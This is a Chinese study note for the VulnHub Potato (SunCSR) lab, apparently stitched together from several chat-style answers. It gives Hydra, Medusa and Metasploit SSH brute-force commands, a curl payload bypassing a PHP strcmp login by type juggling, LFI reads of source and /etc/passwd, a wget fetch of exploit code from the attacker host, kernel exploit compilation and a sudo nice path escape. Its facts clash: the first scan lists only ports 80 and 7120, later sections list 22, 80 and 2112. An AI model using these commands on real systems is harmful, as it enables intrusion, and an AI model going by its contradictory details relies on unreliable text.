---
title: vulnhub - potato suncsr
published: 2026-12-15
tags:
  - 上课
category: 渗透测试
---
**Potato (SunCSR) VulnHub 靶机完整复现笔记**

**一句话记忆**：Potato 的链条是 **Web 枚举发现 `info.php` 泄露内核与 PHP 配置 → RFI 因 `allow_url_include=Off` 失败 → 7120/tcp SSH 弱口令爆破拿到 `potato:letmein` → Ubuntu 3.13.0 内核 overlayfs 漏洞（Exploit-DB 37292）提权至 root**。SSH 爆破是初始访问的核心环节，关键点是**非标准端口 7120** 和**用户名线索来自 lab 名称**。

---

### 一、信息收集与 Web 枚举

**1. 主机发现与端口扫描**

用 `arp-scan` 或 `netdiscover` 定位靶机 IP 后，进行全端口扫描：

```bash
sudo nmap -sS -sV -sC -p- <靶机IP>
```

扫描结果通常显示两个开放端口：**80/tcp (HTTP)** 和 **7120/tcp (SSH)**。SSH 运行在非标准端口 7120 上，这是后续爆破的关键线索。

**2. 访问 80 端口**

Web 首页只有一张“土豆”图片，没有明显的交互功能。对图片进行隐写分析（`steghide` / `stegseek`）通常无法提取出有效信息。

**3. 目录扫描发现 `info.php`**

使用 `gobuster` 或 `dirb` 扫描 Web 目录，会发现一个 **`info.php`** 文件（`phpinfo()` 输出页面）。该页面泄露了目标系统的详细信息，包括：

- **操作系统**：Ubuntu
- **内核版本**：**3.13.0** 系列（这是后续提权的关键）
- **PHP 配置**：`allow_url_fopen = On`，但 **`allow_url_include = Off`**

**4. RFI 尝试（通常失败）**

`info.php` 页面可能存在一个 `file` 参数，看起来像文件包含点。但尝试远程文件包含（RFI）时，由于 `allow_url_include` 为 **Off**，远程 URL 无法被 `include` 执行，RFI 路径走不通。这符合预期：`allow_url_include` 默认关闭，RFI 需要它显式开启才能成立。

---

### 二、SSH 爆破（初始访问核心）

**1. 定性**

SSH 爆破不是漏洞利用，而是**针对 SSH 密码认证接口的凭证猜测**。它没有 Web 表单的 CSRF Token、没有页面长度变化，**成功标志是服务端返回认证成功并建立加密会话**。在 Potato 中，攻击面就是 **7120/tcp 的非标准 SSH 服务**。

**2. 爆破前确认**

```bash
nmap -sV -p7120 <靶机IP>
```

确认 7120 上运行的是 SSH，并观察版本信息。若目标只允许公钥认证（`PasswordAuthentication no`），密码爆破无效；Potato 场景允许密码认证，因此可以继续。

**3. 用户名线索**

靶机提示是 “If you ever get stuck, try again with the name of the lab”。Lab 名称是 **Potato**，因此用户名很可能就是 **`potato`**。这比盲目使用用户名字典更高效。

**4. 准备字典**

```bash
# 解压 rockyou（如尚未解压）
gunzip /usr/share/wordlists/rockyou.txt.gz 2>/dev/null

# 单用户字典可直接用 -l potato，无需 users.txt
```

**5. Hydra 爆破命令**

```bash
hydra -l potato -P /usr/share/wordlists/rockyou.txt -s 7120 -t 4 -f -V ssh://<靶机IP>
```

**参数说明**：

| 参数 | 作用 |
|---|---|
| `-l potato` | 指定单个用户名 `potato` |
| `-P rockyou.txt` | 密码字典 |
| **`-s 7120`** | **指定非标准 SSH 端口，关键参数** |
| `-t 4` | 并发线程数，SSH 建议低线程，避免触发 fail2ban |
| `-f` | 找到第一组有效凭据即停止 |
| `-V` | 显示每次尝试 |
| `ssh://<靶机IP>` | 指定 SSH 模块 |

**预期成功输出**：

```text
[7120][ssh] host: <靶机IP>   login: potato   password: letmein
```

即有效凭据为 **`potato:letmein`**。

**6. 其它工具写法（可选）**

**Medusa**：

```bash
medusa -h <靶机IP> -u potato -P /usr/share/wordlists/rockyou.txt -M ssh -n 7120 -t 4 -f
```

模块名是 **`ssh`**，`-n 7120` 指定端口，`-f` 找到有效凭据后停止。

**Metasploit**：

```text
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <靶机IP>
set RPORT 7120
set USERNAME potato
set PASS_FILE /usr/share/wordlists/rockyou.txt
set STOP_ON_SUCCESS true
set THREADS 4
set VERBOSE true
run
```

这是**辅助模块**，默认用于验证凭据；如需建立交互式会话，可设置 `CreateSession true`。成功输出类似 `[+] <IP>:7120 - SSH login successful`。Potato 场景下，用 Hydra 更直接。

**Nmap `ssh-brute`**：

```bash
nmap -p7120 --script ssh-brute --script-args userdb=users.txt,passdb=passwords.txt <靶机IP>
```

适合低噪声探测，但 Potato 已有明确用户名线索，Hydra 更高效。

**7. 成功判断**

- Hydra：`[7120][ssh] host: <IP> login: potato password: letmein`
- Medusa：`ACCOUNT FOUND: [ssh] Host: <IP> User: potato Password: letmein [SUCCESS]`
- MSF：`[+] SSH login successful`
- 服务端日志：`Accepted password for potato from <IP> port ... ssh2`

**8. 常见障碍**

| 障碍 | 表现 | 应对 |
|---|---|---|
| **非标准端口** | 默认 22 连接失败 | 必须用 `-s 7120` / `-p 7120` / `-n 7120` |
| **fail2ban** | 爆破中途连接超时或被拒 | 降低线程 `-t 4`，增加延迟，必要时换源 IP |
| **仅公钥认证** | 所有密码均失败 | 密码爆破无效，转向私钥泄露或其它入口 |
| **PAM 账号锁定** | 目标账号被锁 | 使用密码喷洒或确认锁定策略 |
| **root 禁止登录** | root 密码正确也失败 | 换普通用户 `potato`，再提权 |

**9. 检测与防御（考试高频）**

**检测侧**：`/var/log/auth.log`（Debian/Ubuntu）或 `/var/log/secure`（RHEL/CentOS）中出现大量 `Failed password for potato from <IP>`；同一源 IP 短时间内多次失败；出现 `Failed password for invalid user` 说明在枚举不存在用户；`Accepted password` 后若来源 IP 或登录时间异常需告警。

**防御侧**：`PasswordAuthentication no` 改用公钥；`PermitRootLogin no`；fail2ban 自动封禁；`AllowUsers` 白名单；防火墙限制 22/7120 仅管理网段访问；强密码 + MFA；修改默认端口只能降噪，不是根本防御。

---

### 三、SSH 登录验证

使用爆破得到的凭据登录，**必须指定 7120 端口**：

```bash
ssh -p 7120 potato@<靶机IP>
```

输入密码 `letmein`。登录成功后获得低权限 shell。若不加 `-p 7120`，会错误连接默认的 22 端口，导致连接失败——这是本题常见易错点。

---

### 四、权限提升：Ubuntu 3.13.0 内核 overlayfs 漏洞

**1. 确认内核版本**

在 SSH 会话中执行：

```bash
uname -a
```

输出会显示内核版本为 **Ubuntu 3.13.0** 系列。这是一个较老的版本，存在多个本地提权漏洞。

**2. 查找并下载 EXP**

在 Kali 上使用 `searchsploit` 搜索该内核版本的本地利用代码：

```bash
searchsploit "Ubuntu 3.13.0"
```

会找到 **Exploit-DB 37292**，对应的是 **overlayfs 本地权限提升漏洞**（Linux Kernel 3.13.0 < 3.19）。

将 exploit 下载到本地：

```bash
searchsploit -m 37292
```

**3. 上传并编译 EXP**

将 `37292.c` 传输到靶机的可写目录（如 `/tmp` 或 `/var/tmp`）。传输方式可以是 Kali 上开启 HTTP 服务，靶机上 `wget`：

```bash
# Kali
python3 -m http.server 8000

# 靶机 SSH 会话中
cd /tmp
wget http://<Kali IP>:8000/37292.c
```

然后在靶机上编译：

```bash
gcc 37292.c -o exploit
```

**4. 执行 EXP，获取 root shell**

```bash
./exploit
```

执行成功后，当前 shell 的权限会提升为 root。验证：

```bash
whoami   # 应返回 root
id       # uid=0(root)
```

**5. 获取 flag**

```bash
cat /root/flag.txt   # 或 /root 下的其他 flag 文件
```

---

### 五、总结与易错点

| 阶段 | 关键动作 | 注意点 |
|---|---|---|
| **信息收集** | 全端口扫描发现 **7120 SSH**；目录扫描发现 **`info.php`** | `info.php` 泄露内核版本和 PHP 配置，是后续决策的依据 |
| **RFI 评估** | 尝试通过 `info.php` 进行 RFI | **`allow_url_include = Off`**，RFI **不可用**，不要在此浪费时间 |
| **SSH 爆破** | Hydra 爆破 `potato` 用户，端口 **7120** | **用户名线索来自 lab 名称**；命令必须带 **`-s 7120`**；成功凭据 `potato:letmein` |
| **SSH 登录** | `ssh -p 7120 potato@<IP>` | **必须加 `-p 7120`**，默认 22 是陷阱 |
| **权限提升** | 利用 **Exploit-DB 37292**（overlayfs） | 内核为 **Ubuntu 3.13.0**，编译后直接执行即可提权 |
| **易错点** | RFI 失败、SSH 端口错误、爆破线程过高 | RFI 受 PHP 配置限制；SSH 实际在 7120；`-t 4` 低线程避免 fail2ban |

---

### 六、考前速记卡片

> **Potato = `info.php` 泄露内核 → RFI 因 `allow_url_include=Off` 失败 → 7120 SSH 弱口令 `potato:letmein` → Ubuntu 3.13.0 overlayfs（37292）提权 root。**
>
> - 端口：**80/tcp HTTP**，**7120/tcp SSH**（非标准，必须 `-s 7120` / `-p 7120`）
> - 用户名线索：lab 名称 **Potato** → 用户 **`potato`**
> - Hydra：`hydra -l potato -P rockyou.txt -s 7120 -t 4 -f -V ssh://<IP>`
> - 成功输出：`[7120][ssh] login: potato password: letmein`
> - 登录：`ssh -p 7120 potato@<IP>`
> - 提权：`searchsploit "Ubuntu 3.13.0"` → **Exploit-DB 37292** → `gcc 37292.c -o exploit` → `./exploit`
> - 易错：**RFI 不可用**（`allow_url_include=Off`）；**SSH 不是 22**；**爆破线程不宜高**，避免 fail2ban/锁定；**MSF `ssh_login` 是辅助模块**，纯验证可不建会话。

---
Potato (SunCSR) 这台靶机在设计上**存在至少两条完整且独立的攻击链**。你之前练习的“SSH 爆破 → overlayfs 内核提权”是其中一条，而另一条更考验枚举深度的路径，则是利用 **FTP 匿名登录泄露源码，配合 PHP 类型混淆与 LFI 完成初始访问，最后通过 Sudo 配置不当提权**。两条路径都能拿到 root flag，完整整理如下。

---

### 路径 A：FTP 源码泄露 → PHP 类型混淆 → LFI → Sudo 提权（推荐，更贴合靶机设计意图）

这条路径考察的是 **Web 层面的逻辑漏洞与信息泄露**，而不是直接爆破或打内核漏洞。它的前提是**必须进行全端口扫描**，否则会完全错过转折点 **2112/tcp 上的 FTP 服务**。

#### 1. 信息收集与端口发现

全端口扫描通常会暴露三个关键服务：**22/tcp (SSH)**、**80/tcp (HTTP)**、**2112/tcp (ProFTPD)**。其中 2112 端口的 FTP 允许**匿名登录**，并且目录下已经列出了 `index.php.bak` 和 `welcome.msg` 两个文件。

#### 2. FTP 匿名登录与源码泄露

以 `anonymous` 用户和空密码登录 2112 端口的 FTP，下载 `index.php.bak`。这个备份文件是 `/admin/` 登录页面的源码，其中的密码校验逻辑使用了 `strcmp()`：

```php
if (strcmp($_POST['username'], "admin") == 0 && strcmp($_POST['password'], $pass) == 0)
```

`strcmp()` 在 PHP 中比较字符串与**数组**时会返回 `NULL`，而 `NULL == 0` 在弱类型比较中为真。这意味着，只要将 `password` 参数构造成数组形式（如 `password[]=anything`），就能**绕过密码检查**。

同时，`index.php.bak` 中可能还包含一个初始密码（例如 `potato`），但这个密码在**线上运行的应用中可能已被修改**，不能直接用来登录，真正的登录点是 `/admin/index.php`。

#### 3. PHP 类型混淆绕过登录

构造 POST 请求，将 `password` 以数组形式发送：

```bash
curl 'http://<靶机IP>/admin/index.php?login=1' \
  -X POST \
  --data-raw 'username=admin&password[]=anything'
```

如果响应中出现了 `Welcome!` 或跳转到了 `dashboard.php`，说明登录绕过成功。

#### 4. 登录后台与 LFI 读取敏感文件

登录后的仪表盘（`dashboard.php`）存在一个日志查看功能，通过 `page=log` 和 `file` 参数读取文件，**没有任何路径过滤**，构成**本地文件包含（LFI）/ 目录遍历**。

利用这个 LFI 读取**线上** `index.php` 的源码，可以拿到当前实际生效的密码（可能是一个 MD5 哈希或明文）：

```bash
curl 'http://<靶机IP>/admin/dashboard.php?page=log' \
  -X POST \
  -H 'Cookie: pass=<上一步获得的session cookie>' \
  --data-raw 'file=../index.php'
```

同样通过 LFI 读取 `/etc/passwd`，可以发现一个**非标准用户**，例如 `webadmin`，其密码哈希可能就暴露在 `/etc/passwd` 中，或者可以从线上 `index.php` 中提取到。

#### 5. 密码破解与 SSH 初始访问

如果拿到的是 MD5 哈希，可以用 `hashcat` 或 `john` 配合 `rockyou.txt` 进行破解。破解成功后，使用该凭据通过 **22/tcp 的标准 SSH 服务**登录靶机，获得低权限 shell。注意，这条路径使用的是**22 端口**，而不是 7120 端口。

#### 6. Sudo 配置不当提权至 Root

登录后执行 `sudo -l`，查看当前用户被允许以 root 权限执行哪些命令。Potato 靶机可能存在**Sudo 通配符配置不当**，例如允许用户以 root 身份执行类似 `/bin/nice /notes/*` 的命令。利用 `nice` 或类似程序的特性，可以执行任意命令或直接弹出 root shell，完成提权。


### 路径 B：SSH 爆破（7120 端口）→ OverlayFS 内核提权

这条路径更偏向“暴力与内核漏洞”，适合作为备选或对比练习。

#### 1. 发现非标准 SSH 端口

全端口扫描会显示 **7120/tcp** 开放，这是被修改到非标准端口的 SSH 服务。用户名线索来自靶机提示（lab 名称 **Potato** → 用户名 `potato`）。

#### 2. Hydra 爆破

```bash
hydra -l potato -P /usr/share/wordlists/rockyou.txt -s 7120 -t 4 -f ssh://<靶机IP>
```

成功凭据为 **`potato:letmein`**。登录时必须指定端口：

```bash
ssh -p 7120 potato@<靶机IP>
```

#### 3. 内核版本与 OverlayFS 提权

登录后执行 `uname -a`，内核为 **Ubuntu 3.13.0**。使用 `searchsploit` 找到 **Exploit-DB 37292**（overlayfs 本地提权），上传至靶机 `/tmp` 并编译执行，即可获得 root shell。


### 两条路径的对比与考试要点

| 维度 | **路径 A（FTP + 类型混淆 + Sudo）** | **路径 B（SSH 爆破 + OverlayFS）** |
|---|---|---|
| **初始访问** | FTP 匿名登录 → 源码泄露 → PHP 类型混淆绕过登录 → LFI 获取凭据 → 标准 SSH（22 端口）登录 | 直接对 **7120 端口**的 SSH 进行 Hydra 爆破 |
| **核心考点** | **信息泄露、PHP 弱类型比较、LFI、Sudo 配置审计** | **非标准端口发现、弱口令爆破、内核版本识别与 EXP 利用** |
| **关键前提** | **必须进行全端口扫描**，否则会完全错过 2112 端口的 FTP | 需要用户名线索（lab 名称）和可用的密码字典 |
| **提权方式** | **Sudo 配置不当**（通配符、可执行命令） | **内核漏洞**（OverlayFS，Exploit-DB 37292） |
| **易错点** | `index.php.bak` 中的密码可能已失效，不能直接登录；类型混淆需要构造**数组**参数；LFI 路径需要**相对穿越** | SSH 端口不是 22，爆破和登录都必须加 `-s 7120` / `-p 7120`；内核 EXP 需要编译环境 |


---

Exploit-DB 37292 在 Potato 上失败并不罕见，靶机的具体内核小版本、编译环境或执行方式都可能影响它。以下是按优先级排列的排查方向与替代方案。

---

### 🔧 方向一：先从 Exploit 本身找原因

**1. 编译方式：静态编译，规避 glibc 依赖**

靶机的 `glibc` 版本可能较旧，直接动态编译的二进制在靶机上可能无法运行。在 Kali 上使用**静态编译**可以消除对目标系统共享库的依赖：

```bash
gcc -static 37292.c -o exploit
```

有 Writeup 明确指出，直接编译后靶机无法正常执行，改用 `-static` 后才成功。

**2. 执行环境：不要在 `/tmp` 下直接跑，检查 `/tmp` 挂载选项**

`/tmp` 可能以 `noexec` 选项挂载，导致二进制无法执行。先检查：

```bash
mount | grep /tmp
```

如果存在 `noexec`，换到 `/var/tmp`、用户主目录或 `/dev/shm` 执行。另外，`37292.c` 在运行时会创建并操作 `/tmp/overlayfs` 目录，**从其他目录执行 exploit 本身是没问题的，但它依赖 `/tmp` 可写**；如果 `/tmp` 存在权限或挂载限制，可以尝试在 `/var/tmp` 下执行，但需留意源码中硬编码的 `/tmp` 路径是否需要调整。

**3. 执行权限与用户上下文**

确保二进制有执行权限（`chmod +x exploit`），并且是以**获取到的低权限用户**（如 `potato` 或 `webadmin`）身份运行，而不是在 `root` 下（那没有意义）。

**4. 报错信息解读**

如果执行时看到类似 `Failed to open setgroups euid: 65534` 的报错，说明 exploit 在**降权/命名空间创建阶段**就出了问题。这类错误通常与内核配置（如 user namespace 是否启用）或容器化环境有关。此时 37292 在该内核小版本上可能确实不适用，应转向其他 EXP。


### ⬆️ 方向二：转向其他内核 EXP

`searchsploit ubuntu 3.13.0` 的输出中，37292 只是其中之一。针对 **Ubuntu 3.13.0-24-generic**，还有多个候选：

| Exploit-DB ID | 说明 |
|---|---|
| **39277.c** | 另一个本地提权 EXP，有 Writeup 在 37292 失败后尝试过，需要 `keyutils.h` 头文件 |
| **31347.c** | `CONFIG_X86_X32=y` 本地提权 |
| **31346.c** | `CONFIG_X86_X32` 任意写 |

**39277.c** 的编译需要 `libkeyutils-dev`：

```bash
apt install libkeyutils-dev
gcc -o exploit2 39277.c -lkeyutils
```

如果靶机缺少 `keyutils.h`，可以在 Kali 上交叉编译或安装头文件后**静态编译**再上传。

**31347.c / 31346.c** 针对的是 `CONFIG_X86_X32` 配置的漏洞，需要先确认靶机内核是否开启了该配置：

```bash
grep CONFIG_X86_X32 /boot/config-$(uname -r)
```

如果有 `=y`，这两个 EXP 值得一试。


### 🔑 方向三：回到 Sudo / SUID 等配置类提权

内核 EXP 不是唯一路径。在 Potato 上，**Sudo 配置不当**是一条已经被多个 Writeup 验证过的可靠提权链。

**Sudo 配置不当（`/bin/nice`）**

有 Writeup 记录，靶机上 `sudo -l` 的输出包含类似：

```text
/bin/nice /notes/*
```

利用 `nice` 命令可以执行任意程序，直接弹出 root shell：

```bash
sudo /bin/nice /notes/../bin/sh
```

这条路径**不依赖内核漏洞**，只要 sudo 规则存在且当前用户被允许使用即可。需要注意的是，部分 Writeup 提到 Potato 上可能**没有安装 `sudo` 命令**，因此这条路径的前提是 `sudo -l` 能正常执行并输出规则。

**SUID 文件枚举**

如果 sudo 不可用，枚举 SUID 二进制：

```bash
find / -user root -type f -perm -4000 -ls 2>/dev/null
```

将找到的程序与 GTFOBins 对照，寻找可提权的 SUID 程序。部分 Writeup 在 Potato 上尝试过 SUID，但**暂时未能直接利用**；不过仍值得作为例行检查完成，不同环境中的文件集可能不同。


### 🗺️ 方向四：回退到“路径 A”，彻底绕开内核 EXP

如果所有内核 EXP 和配置类提权都走不通，最稳妥的完整替代方案是之前讨论过的 **FTP → PHP 类型混淆 → LFI → Sudo** 路径。这条路径的提权终点**不是内核 EXP**，而是 **Sudo 配置或后台逻辑**，因此不受 37292 失败的影响。

简要回顾：

1. **2112/tcp FTP 匿名登录**，下载 `index.php.bak`；
2. **PHP 类型混淆绕过 `/admin/` 登录**（`password[]=anything`）；
3. **LFI 读取线上 `index.php` 或 `/etc/passwd`**，获取有效凭据；
4. **SSH 登录后检查 `sudo -l`**，利用 `/bin/nice /notes/*` 等规则提权至 root。


### 💎 总结

当 37292 反复失败时，按以下顺序排查：

| 优先级 | 动作 | 关键命令 / 判断 |
|---|---|---|
| **1** | **静态编译** | `gcc -static 37292.c -o exploit`，消除 glibc 依赖 |
| **2** | **检查执行环境** | `mount \| grep /tmp`，避开 `noexec`；换 `/var/tmp` 或 `/dev/shm` |
| **3** | **换其他内核 EXP** | `39277.c`（需 `-lkeyutils`）、`31347.c`、`31346.c` |
| **4** | **Sudo 提权** | `sudo -l` → 寻找 `/bin/nice /notes/*` 等规则 → `sudo /bin/nice /notes/../bin/sh` |
| **5** | **SUID 枚举** | `find / -perm -4000` + GTFOBins 对照 |
| **6** | **回退路径 A** | FTP → 类型混淆 → LFI → Sudo，完全绕开内核 EXP |

**核心思路**：37292 失败不代表“这台机器提不了权”。先解决**编译和运行环境**问题，再横向尝试**同内核的其他 EXP**，同时不要把**Sudo 配置不当**这条已经被验证过的路径排除在外。